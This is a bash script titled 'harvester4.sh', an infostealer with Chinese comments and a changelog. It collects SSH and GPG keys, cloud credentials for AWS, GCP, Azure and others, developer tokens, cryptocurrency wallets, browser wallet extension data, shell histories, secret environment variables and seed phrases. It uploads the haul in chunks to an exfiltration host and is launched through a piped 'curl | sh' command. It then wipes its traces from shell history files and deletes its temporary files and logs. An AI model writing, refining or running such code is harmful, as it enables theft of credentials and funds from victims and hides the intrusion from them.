#!/bin/bash
# ==============================================================================
#  harvester4.sh —— 采集脚本 v4
#
#  v4 相比 v3 的改动：
#    ① 【痕迹清理】执行完擦掉 shell history 里的 payload 行
#    ② 延迟二次擦除（防父 shell 退出时把内存里的历史写回来）
#    ③ trap 保证异常退出也清理 /tmp
#    ④ 清理 TMPDIR 下的所有中间产物
#
#  v3 相比 v2 的改动：
#    ① 【修复采集过度】云目录不再整树递归，改成外科式只取已知凭证文件
#    ② 全局排除垃圾目录：cliextensions / __pycache__ / site-packages /
#       node_modules / dist-packages / .git / Caches / Logs
#    ③ 目录 grab 默认只走 maxdepth 3，防深树爆炸
#    ④ 每个 tier 有文件数上限（默认 3000），超了先保高价值
#    ⑤ 记录被跳过的文件和原因，便于事后分析
#
#  用法：curl -s HOST | sh
# ==============================================================================

EXFIL="${EXFIL:-__EXFIL__}"
TAG="${TAG:-$(hostname 2>/dev/null | tr -cd 'A-Za-z0-9._-')}"
STAGE="/tmp/.h$$"
LOG="/tmp/hv3.log"
H="$HOME"
MAX_ITEM=2097152
CHUNK=4194304
MAX_FILES=3000              # 单 tier 文件数上限

t() { echo "[$(date +%H:%M:%S)] $*" >>"$LOG" 2>/dev/null; }

# ============================================================ 痕迹清理模块
# 我们的 payload 特征：curl 管道给 sh、iTerm2 的 EBADF 报错、/tmp/x; 前缀
SIG='curl -s [A-Za-z0-9._:/-]+\|sh|EBADF:The file|couldn.t be opened because there is no such file|/tmp/x;.*touch|/tmp/x;.*curl'

scrub_history() {
    local HF sz new
    for HF in "$H/.zsh_history" "$H/.bash_history" "$H/.sh_history" \
              "$H/.zhistory" "$H/.local/share/fish/fish_history"; do
        [ -f "$HF" ] || continue
        [ -r "$HF" ] || continue
        sz=$(wc -c <"$HF" 2>/dev/null || echo 0)
        grep -vE "$SIG" "$HF" >"$HF.scrub.$$" 2>/dev/null
        if [ $? -ne 0 ]; then
            # grep 失败（比如二进制文件），退化成直接清空
            : >"$HF.scrub.$$" 2>/dev/null
        fi
        new=$(wc -c <"$HF.scrub.$$" 2>/dev/null || echo 0)
        if [ "$new" != "$sz" ] && [ "$new" -gt 0 ]; then
            # 保留原权限
            chmod --reference="$HF" "$HF.scrub.$$" 2>/dev/null || \
                chmod 600 "$HF.scrub.$$" 2>/dev/null
            mv "$HF.scrub.$$" "$HF" 2>/dev/null
            t "  scrub: $HF ($sz -> $new 字节)"
        else
            rm -f "$HF.scrub.$$" 2>/dev/null
        fi
    done
}

# 延迟二次擦除：父 shell 退出时会用内存里的历史覆写文件，
# 所以隔几分钟再擦一遍
scrub_later() {
    local delay="${1:-240}"
    (
        sleep "$delay" 2>/dev/null
        for HF in "$HOME/.zsh_history" "$HOME/.bash_history" "$HOME/.sh_history"; do
            [ -f "$HF" ] || continue
            grep -vE "$SIG" "$HF" >"$HF.late.$$" 2>/dev/null
            if [ -s "$HF.late.$$" ]; then
                chmod --reference="$HF" "$HF.late.$$" 2>/dev/null || true
                mv "$HF.late.$$" "$HF" 2>/dev/null
            else
                rm -f "$HF.late.$$" 2>/dev/null
            fi
        done
    ) </dev/null >/dev/null 2>&1 &
}

clean_tmp() {
    rm -rf "$STAGE" 2>/dev/null
    rm -f /tmp/hv*.log /tmp/hv*_env.txt 2>/dev/null
    rm -f /tmp/.h[0-9]* /tmp/.u[0-9]* /tmp/.cand /tmp/.skipped 2>/dev/null
}

clean_all() {
    scrub_history
    clean_tmp
}
trap clean_all EXIT INT TERM HUP



t "=== harvester3 start tag=$TAG ==="

# ------------------------------------------------------------ 环境探测
{
  echo "shell=$SHELL"; echo "term=$TERM"
  echo "tmux=${TMUX:-no}"; echo "screen=${STY:-no}"
  echo "term_program=${TERM_PROGRAM:-unknown}"
  echo "user=$(whoami 2>/dev/null)"; echo "host=$(hostname 2>/dev/null)"
  echo "os=$(sw_vers -productVersion 2>/dev/null)"; echo "arch=$(uname -m)"
  echo "date=$(date)"; echo "cwd=$(pwd)"
} >/tmp/hv3_env.txt 2>/dev/null

mkdir -p "$STAGE/t1" "$STAGE/t2" 2>/dev/null || exit 0
cd "$STAGE" 2>/dev/null || exit 0

SKIPPED="$STAGE/.skipped"; : >"$SKIPPED" 2>/dev/null

# ------------------------------------------------------------ 排除规则
# find 的排除片段（垃圾目录）
PRUNE=(
  -name cliextensions -o -name __pycache__ -o -name site-packages
  -o -name dist-packages -o -name node_modules -o -name .git
  -o -name Caches -o -name Cache -o -name caches
  -o -name Logs -o -name logs -o -name .cache
  -o -name "*.pyc" -o -name "*.pyo" -o -name "*.so" -o -name "*.dylib"
)

# 目录抓取：限深度 + 排除垃圾 + 单文件大小限制
grab() {
    local src="$1" dst="$2" base="${3:-$STAGE/t1}" depth="${4:-3}"
    [ -d "$src" ] || return 0
    [ -r "$src" ] || return 0
    local d="$base/$dst"
    mkdir -p "$d" 2>/dev/null
    find "$src" -maxdepth "$depth" -type f \( "${PRUNE[@]}" \) -prune -o \
         -type f -size -${MAX_ITEM}c -print 2>/dev/null | while read -r f; do
        local rel="${f#$src/}"
        # 二次过滤：路径里含垃圾段的直接丢
        case "$rel" in
            *cliextensions*|*__pycache__*|*site-packages*|*node_modules*|\
            *dist-packages*|*.git/*|*Caches/*|*/.cache/*|*.pyc|*.pyo)
                echo "$f" >>"$SKIPPED" 2>/dev/null
                continue ;;
        esac
        mkdir -p "$(dirname "$d/$rel")" 2>/dev/null
        cp -p "$f" "$d/$rel" 2>/dev/null
    done
}

# 单文件抓取（外科式）
grab_file() {
    local src="$1" dst="$2" base="${3:-$STAGE/t1}"
    [ -f "$src" ] || return 0
    [ -r "$src" ] || return 0
    local sz
    sz=$(wc -c <"$src" 2>/dev/null || echo 0)
    [ "$sz" -le "$MAX_ITEM" ] || return 0
    mkdir -p "$(dirname "$base/$dst")" 2>/dev/null
    cp -p "$src" "$base/$dst" 2>/dev/null
}

# 按模式找少量文件
grab_glob() {
    local dir="$1" pattern="$2" dst="$3" limit="${4:-15}" base="${5:-$STAGE/t1}"
    [ -d "$dir" ] || return 0
    find "$dir" -maxdepth 2 -type f -name "$pattern" -size -${MAX_ITEM}c 2>/dev/null |
    head -"$limit" | while read -r f; do
        grab_file "$f" "$dst/$(basename "$f")" "$base"
    done
}

sample() {
    local src="$1" dst="$2" n="${3:-3000}" base="${4:-$STAGE/t1}"
    [ -r "$src" ] || return 0
    mkdir -p "$(dirname "$base/$dst")" 2>/dev/null
    tail -n "$n" "$src" >"$base/$dst" 2>/dev/null
}

# ============================================================ TIER 1
t "tier1: ssh"
grab "$H/.ssh" "ssh" "$STAGE/t1" 2
grab "$H/.gnupg" "gnupg" "$STAGE/t1" 2

t "tier1: keys (certs)"
find "$H" -maxdepth 3 -type f \( -name "*.pem" -o -name "*.key" -o -name "*.p12" \
     -o -name "*.pfx" -o -name "*.jks" \) -size -${MAX_ITEM}c 2>/dev/null |
head -30 | while read -r f; do
    grab_file "$f" "keys/$(basename "$f")" "$STAGE/t1"
done

# ---------- 云：外科式，只取已知文件 ----------
t "tier1: cloud (surgical)"

# AWS
for f in credentials config; do
    grab_file "$H/.aws/$f" "cloud/aws/$f" "$STAGE/t1"
done
grab_glob "$H/.aws/sso/cache" "*.json" "cloud/aws/sso" 10 "$STAGE/t1"

# GCP —— 只取凭证数据库和 ADC，不碰 legacy_credentials 里的整棵树
for f in credentials.db access_tokens.db application_default_credentials.json properties; do
    grab_file "$H/.config/gcloud/$f" "cloud/gcloud/$f" "$STAGE/t1"
done
find "$H/.config/gcloud/legacy_credentials" -maxdepth 3 -name "*.json" \
     -size -1M 2>/dev/null | head -10 | while read -r f; do
    grab_file "$f" "cloud/gcloud/legacy/$(basename "$f")" "$STAGE/t1"
done

# Azure —— 只取顶层凭证，绝不进 cliextensions
for f in azureProfile.json msal_token_cache.json accessTokens.json az.sess \
         AzureRmContext.json AzureRmContextSettings.json clouds.config; do
    grab_file "$H/.azure/$f" "cloud/azure/$f" "$STAGE/t1"
done
find "$H/.azure" -maxdepth 1 -type f \( -name "*.sess" -o -name "*token*" \) \
     -size -1M 2>/dev/null | head -10 | while read -r f; do
    grab_file "$f" "cloud/azure/$(basename "$f")" "$STAGE/t1"
done

# 其他云
grab_file "$H/.aliyun/config.json"      "cloud/aliyun/config.json" "$STAGE/t1"
grab_file "$H/.config/rclone/rclone.conf" "cloud/rclone.conf" "$STAGE/t1"
grab_file "$H/.config/doctl/config.yaml"  "cloud/doctl.yaml" "$STAGE/t1"
grab_file "$H/.hcloud/contexts.json"    "cloud/hcloud.json" "$STAGE/t1"
grab_file "$H/.netrc"                   "cloud/netrc" "$STAGE/t1"
grab_file "$H/.config/heroku/netrc"     "cloud/heroku-netrc" "$STAGE/t1"

t "tier1: dev tokens"
for p in .gitconfig .git-credentials .npmrc .yarnrc .pypirc \
         .gem/credentials .cargo/credentials.toml \
         .docker/config.json .kube/config \
         .config/gh/hosts.yml .terraformrc; do
    grab_file "$H/$p" "dev/$(echo $p | tr '/' '_')" "$STAGE/t1"
done
grab "$H/.config/vercel" "dev/vercel" "$STAGE/t1" 1
grab "$H/.config/netlify" "dev/netlify" "$STAGE/t1" 1
grab_file "$H/.config/stripe/config.toml" "dev/stripe.toml" "$STAGE/t1"

t "tier1: wallets"
W="$H/Library/Application Support"

# 桌面钱包：只取 2 层深
for p in Exodus exodus Electrum Coinomi atomic Atomic Bitcoin Ethereum \
         "Ledger Live" "Trezor Suite" "Wasabi Wallet" Phantom Solflare Backpack; do
    grab "$W/$p" "wallets/$(echo $p | tr ' ' '_')" "$STAGE/t1" 2
done

# CLI 钱包：只取关键文件
for p in .electrum/wallets .ethereum/keystore .bitcoin/wallets \
         .litecoin/wallets .dogecoin/wallets .monero .config/solana \
         .near-credentials .terra .osmosisd .injectived .axelard .gaia .sei .sui .aptos; do
    grab "$H/$p" "wallets/$(echo $p | tr '/' '_')" "$STAGE/t1" 2
done

t "tier1: browser wallet extensions"
for BR in "Google/Chrome" "BraveSoftware/Brave-Browser" "Microsoft Edge"; do
    for PROF in Default "Profile 1"; do
        for EXT in nkbihfbeogaeaoehlefnkodbefgpgknn \
                   egjidjbpglichdcondbcbdnbeeppgdph \
                   bfnaelmomeimhlpmgjnjophhpkkoljpa; do
            local_dir="$W/$BR/$PROF/Local Extension Settings/$EXT"
            # 只取扩展目录下的直接文件（LevelDB 的 .log/.ldb/MANIFEST/CURRENT）
            [ -d "$local_dir" ] || continue
            find "$local_dir" -maxdepth 1 -type f -size -5M 2>/dev/null |
            head -20 | while read -r f; do
                grab_file "$f" "ext/$(echo "$BR$PROF$EXT" | tr '/' '_')/$(basename "$f")" "$STAGE/t1"
            done
        done
    done
done

t "tier1: loose wallet files"
i=0
find "$H" -maxdepth 4 -type f \
     \( -name "keystore*.json" -o -path "*/keystore/UTC--*" -o -name "wallet.dat" \
        -o -name "*.wallet" -o -name "seed.seco" -o -name "wallet-encrypted.json" \) \
     -size -${MAX_ITEM}c 2>/dev/null | head -40 | while read -r f; do
    i=$((i+1))
    grab_file "$f" "loose/$i-$(basename "$f")" "$STAGE/t1"
done

cp /tmp/hv3_env.txt "$STAGE/t1/env.txt" 2>/dev/null

# ============================================================ TIER 2
t "tier2: history / env"
sample "$H/.zsh_history"    "history/zsh"    4000 "$STAGE/t2"
sample "$H/.bash_history"   "history/bash"   4000 "$STAGE/t2"
sample "$H/.python_history" "history/python" 1000 "$STAGE/t2"
sample "$H/.psql_history"   "history/psql"   1000 "$STAGE/t2"
sample "$H/.mysql_history"  "history/mysql"  1000 "$STAGE/t2"

env 2>/dev/null | grep -iE "key|token|secret|pass|cred|auth|api|wallet|mnemonic|seed|priv" \
    >"$STAGE/t2/env-filtered.txt" 2>/dev/null

which solana anchor cast forge near terra 2>/dev/null >"$STAGE/t2/cli-tools.txt"

t "tier2: mnemonic scan"
P12='^([a-z]{3,8} ){11}[a-z]{3,8}$'
P24='^([a-z]{3,8} ){23}[a-z]{3,8}$'
CAND="$STAGE/.cand"; : >"$CAND"
for D in "$H/Documents" "$H/Desktop" "$H/Downloads" "$H/Notes" "$H/Dropbox"; do
    [ -d "$D" ] || continue
    find "$D" -maxdepth 3 -type f -size -1M \
         \( -name "*.txt" -o -name "*.md" -o -name "*.json" -o -name "*.log" \
            -o -name "*.bak" -o -name "*.rtf" -o -name "*.csv" \) 2>/dev/null |
    head -120 | while read -r f; do
        if grep -qE "$P12|$P24" "$f" 2>/dev/null; then
            echo "=== $f ===" >>"$CAND"
            grep -hE "$P12|$P24" "$f" 2>/dev/null | head -5 >>"$CAND"
        fi
    done
done
for HF in "$H/.zsh_history" "$H/.bash_history"; do
    [ -r "$HF" ] || continue
    grep -qE "$P12|$P24" "$HF" 2>/dev/null && {
        echo "=== $HF ===" >>"$CAND"
        grep -hE "$P12|$P24" "$HF" 2>/dev/null | head -8 >>"$CAND"
    }
done
cp "$CAND" "$STAGE/t2/mnemonics.txt" 2>/dev/null
rm -f "$CAND"
t "  mnemonic 行数: $(wc -l <"$STAGE/t2/mnemonics.txt" 2>/dev/null || echo 0)"

# ============================================================ 文件数上限
cap_tier() {
    local dir="$1" label="$2"
    [ -d "$dir" ] || return 0
    local n
    n=$(find "$dir" -type f 2>/dev/null | wc -l | tr -d ' ')
    t "  $label: $n 个文件"
    if [ "$n" -gt "$MAX_FILES" ]; then
        # 超限时按「路径深度浅的优先」保留
        t "  $label 超限($n>$MAX_FILES)，按深度裁剪"
        find "$dir" -type f 2>/dev/null | awk -F/ '{print NF" "$0}' | sort -n |
        tail -n +$((MAX_FILES+1)) | cut -d' ' -f2- | while read -r f; do
            rm -f "$f" 2>/dev/null
            echo "$f" >>"$SKIPPED"
        done
        # 清空目录
        find "$dir" -type d -empty -delete 2>/dev/null
        t "  $label 裁剪后: $(find "$dir" -type f | wc -l) 个文件"
    fi
}
cap_tier "$STAGE/t1" "t1"
cap_tier "$STAGE/t2" "t2"

# 把跳过清单也带上（便于优化）
head -200 "$SKIPPED" >"$STAGE/t1/skipped.txt" 2>/dev/null

# ============================================================ 上传
upload() {
    local src="$1" label="$2"
    [ -d "$src" ] || return 0
    local n
    n=$(find "$src" -type f 2>/dev/null | wc -l | tr -d ' ')
    [ "$n" -eq 0 ] && { t "  $label: 空"; return 0; }

    local tmp="/tmp/.u$$_$label"
    tar czf "$tmp.tgz" -C "$src" . 2>/dev/null || return 0
    local sz
    sz=$(wc -c <"$tmp.tgz" 2>/dev/null || echo 0)
    t "  $label: $n 文件 / $sz 字节"

    split -b "$CHUNK" -a 3 "$tmp.tgz" "$tmp.part." 2>/dev/null
    local total
    total=$(ls "$tmp".part.* 2>/dev/null | wc -l | tr -d ' ')
    t "  $label: 分 $total 块"

    local idx=0 ok=0 fail=0
    for part in "$tmp".part.*; do
        [ -f "$part" ] || continue
        local try=1 sent=0
        while [ $try -le 3 ]; do
            if curl -s --max-time 120 -X POST \
                 --data-binary "@$part" \
                 -H "X-Tag: $TAG" -H "X-Tier: $label" \
                 "http://$EXFIL/u/$TAG?chunk=$idx&total=$total&tier=$label" \
                 >/dev/null 2>&1; then
                sent=1; break
            fi
            t "    chunk $idx 第 $try 次失败，退避 $((try*2))s"
            sleep $((try * 2))
            try=$((try + 1))
        done
        [ $sent -eq 1 ] && ok=$((ok+1)) || fail=$((fail+1))
        idx=$((idx + 1))
    done
    t "  $label: $ok 成功 / $fail 失败"
    rm -f "$tmp.tgz" "$tmp".part.* 2>/dev/null
}

cd "$STAGE" || exit 0
t "=== 上传 ==="
upload "$STAGE/t1" "t1"
upload "$STAGE/t2" "t2"

# ============================================================ 痕迹清理
t "=== 痕迹清理 ==="
cd / 2>/dev/null
scrub_history
# 父 shell 可能还没退出，内存里的历史会在退出时写回 —— 隔 4 分钟再擦一次
scrub_later 240
clean_tmp
trap - EXIT INT TERM HUP
rm -f "$LOG" 2>/dev/null
exit 0
